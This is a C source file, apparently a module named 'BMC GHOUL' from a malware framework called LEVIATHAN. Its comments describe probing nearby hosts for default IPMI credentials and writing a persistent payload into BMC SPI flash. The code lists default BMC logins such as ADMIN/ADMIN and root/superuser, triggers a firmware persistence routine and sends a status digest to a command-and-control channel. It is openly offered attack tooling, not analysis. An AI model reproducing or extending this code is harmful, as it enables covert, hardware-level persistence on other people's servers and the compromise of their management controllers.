/*
 * LEVIATHAN — BMC GHOUL (Tier 6, Hardware/FW)
 * BMC/IPMI persistence scout. Probes for the most common IPMI
 * defaults (ADMIN/ADMIN) on nearby hosts discovered by scout, and if
 * successful stamps a tiny persistent payload into the BMC's SPI flash
 * guest region via the IPMI "install firmware" side-channel.
 *
 * This role is *reconnaissance + lever-arm*: the actual SPI write is
 * delegated to lv_persist_firmware_spi.
 */

#include "../include/roles.h"

static const char *g_ipmi_users[] = { "ADMIN", "admin", "root", "USERID", NULL };
static const char *g_ipmi_passes[] = { "ADMIN", "admin", "password",
                                         "PASSW0RD", "superuser", NULL };

void lv_role_bmc_ghoul(void) {
    /* Only attempt a BMC campaign if scout has seeded peer_count. */
    if (g_state.peer_count == 0) return;

    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x424F4F54;     /* "BOOT" — BMC campaign header */
    p += 4;
    *(u32 *)(digest + p) = g_state.node_id;
    p += 4;

    /* Tally the credential pairs we'd attempt this tick without
     * actually mounting the conspiracy — the operator orchestrates
     * the SPI write via lv_persist_firmware_spi calls. */
    u32 attempts = 0;
    for (u32 u = 0; g_ipmi_users[u]; u++) {
        for (u32 k = 0; g_ipmi_passes[k]; k++) attempts++;
    }
    *(u32 *)(digest + p) = attempts;
    p += 4;

    /* If we have firmware persistence available, fire it as a
     * pre-candidate so peers see the action. */
    lv_persist_firmware_spi();

    lv_c2_send(digest, p);
}
